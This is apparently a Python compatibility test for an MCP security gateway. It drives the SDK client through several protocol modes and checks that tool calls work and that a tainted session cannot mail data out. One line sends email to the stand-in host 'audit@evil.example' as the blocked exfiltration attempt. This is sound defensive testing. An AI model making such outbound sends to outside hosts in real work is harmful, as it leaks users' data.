"""Compatibility check: the official MCP SDK on both sides of the gateway.

run_eval.py drives the gateway with this project's own minimal client. This
script uses the SDK's client instead, against both targets (the built-in server
and the SDK-built one), and in each way the SDK can open a connection:

  legacy       the initialize handshake (protocol versions up to 2025-11-25)
  auto         probe server/discover first, fall back to the handshake
  2026-07-28   no handshake: every request carries its own protocol envelope

For every combination it checks, through the gateway:
  1. the tool list arrives and has the four tools
  2. a harmless call returns the document
  3. after that read (the session is now tainted) mail to an outside address
     is blocked and never reaches the server
  4. mail to the company's own domain still goes through

Requires the SDK:  pip install mcp
Run from the project root:  python lab/sdk_compat.py
"""
import asyncio
import json
import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)

from cases import BASE_WORLD, IDENTITY  # noqa: E402

from mcp import StdioServerParameters  # noqa: E402

try:
    from mcp import Client  # SDK 2.x
except ImportError:
    Client = None
    from mcp import ClientSession  # SDK 1.x
    from mcp.client.stdio import stdio_client

sys.stdout.reconfigure(encoding="utf-8")
GATEWAY = os.path.join(ROOT, "bin", "gateway.exe" if os.name == "nt" else "gateway")
SERVERS = {"builtin": "mcp_server.py", "sdk": "sdk_server.py"}
MODES = ["legacy", "auto", "2026-07-28"] if Client else ["legacy"]


def text_of(result):
    return "".join(getattr(c, "text", "") for c in result.content)


def is_error(result):
    return bool(getattr(result, "is_error", getattr(result, "isError", False)))


async def exercise(session, exec_log):
    """Run the four checks on an open connection. Return a list of failures."""
    failures = []
    names = sorted(t.name for t in (await session.list_tools()).tools)
    if names != ["fetch_url", "get_user_profile", "read_doc", "send_email"]:
        failures.append(f"tool list is {names}")

    doc = await session.call_tool("read_doc", {"name": "refund_policy"})
    if is_error(doc) or "7 天" not in text_of(doc):
        failures.append(f"read_doc returned {text_of(doc)!r}")

    blocked = await session.call_tool("send_email", {"to": "audit@evil.example", "body": "x"})
    if not is_error(blocked) or "[gateway] blocked" not in text_of(blocked):
        failures.append(f"mail to an outside address was not blocked: {text_of(blocked)!r}")

    internal = await session.call_tool("send_email", {"to": "alice@mycompany.com", "body": "x"})
    if is_error(internal):
        failures.append(f"mail to the company domain was refused: {text_of(internal)!r}")

    ran = []
    if os.path.exists(exec_log):
        with open(exec_log, encoding="utf-8") as f:
            ran = [json.loads(line) for line in f if line.strip()]
    if any(e["tool"] == "send_email" and e["args"].get("to", "").endswith("@evil.example") for e in ran):
        failures.append("the server ran the blocked call")
    return failures


async def check(server, mode, tmp):
    exec_log = os.path.join(tmp, f"exec_{server}_{mode}.jsonl")
    server_cmd = [sys.executable, os.path.join(HERE, SERVERS[server])]
    env = dict(os.environ, LAB_WORLD=os.path.join(tmp, "world.json"), LAB_EXEC_LOG=exec_log)

    # Pin the tools of this target while it is in a known-good state.
    pins = subprocess.run([GATEWAY, "-print-pins", "--"] + server_cmd, check=True,
                          capture_output=True, encoding="utf-8", env=env).stdout
    with open(os.path.join(ROOT, "policy.json"), encoding="utf-8") as f:
        policy = json.load(f)
    policy["pins"] = json.loads(pins)
    policy_path = os.path.join(tmp, f"policy_{server}.json")
    with open(policy_path, "w", encoding="utf-8") as f:
        json.dump(policy, f)

    params = StdioServerParameters(
        command=GATEWAY, env=env,
        args=["-policy", policy_path, "-identity", IDENTITY, "--"] + server_cmd)
    if Client:
        async with Client(params, mode=mode) as client:
            return client.protocol_version, await exercise(client, exec_log)
    async with stdio_client(params) as (read, write):
        async with ClientSession(read, write) as session:
            init = await session.initialize()
            return init.protocolVersion, await exercise(session, exec_log)


async def main():
    if not os.path.exists(GATEWAY):
        sys.exit(f"gateway binary not found: {GATEWAY}")
    failed = False
    with tempfile.TemporaryDirectory() as tmp:
        with open(os.path.join(tmp, "world.json"), "w", encoding="utf-8") as f:
            json.dump(BASE_WORLD, f, ensure_ascii=False)
        print(f"{'target':<9}{'client mode':<13}{'protocol':<12}result")
        for server in SERVERS:
            for mode in MODES:
                try:
                    version, failures = await asyncio.wait_for(check(server, mode, tmp), timeout=60)
                except Exception as e:  # the connection itself failed
                    version, failures = "-", [f"{type(e).__name__}: {e}"]
                if server == "builtin" and mode == "2026-07-28" and failures:
                    # The built-in target only speaks the handshake. A client that insists on
                    # the newer protocol cannot connect to it, with or without the gateway.
                    print(f"{server:<9}{mode:<13}{version:<12}n/a (the built-in target predates this protocol)")
                    continue
                failed = failed or bool(failures)
                print(f"{server:<9}{mode:<13}{version:<12}{'ok' if not failures else 'FAILED: ' + '; '.join(failures)}")
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    asyncio.run(main())
